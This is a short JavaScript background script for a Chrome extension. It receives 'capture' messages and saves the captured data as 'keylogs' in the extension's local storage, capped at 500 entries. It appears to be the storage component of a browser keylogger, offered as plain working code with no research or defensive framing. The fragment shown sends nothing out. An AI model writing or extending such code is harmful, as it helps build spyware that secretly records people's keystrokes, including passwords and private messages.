chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
    if (request.action === 'capture') {
        const log = request.data;

        chrome.storage.local.get(['keylogs'], (result) => {
            const logs = result.keylogs || [];
            logs.unshift(log);
            // Keep only last 500 logs to save space
            if (logs.length > 500) logs.pop();
            
            chrome.storage.local.set({ keylogs: logs }, () => {
                console.log('Log saved to storage');
            });
        });
    }
});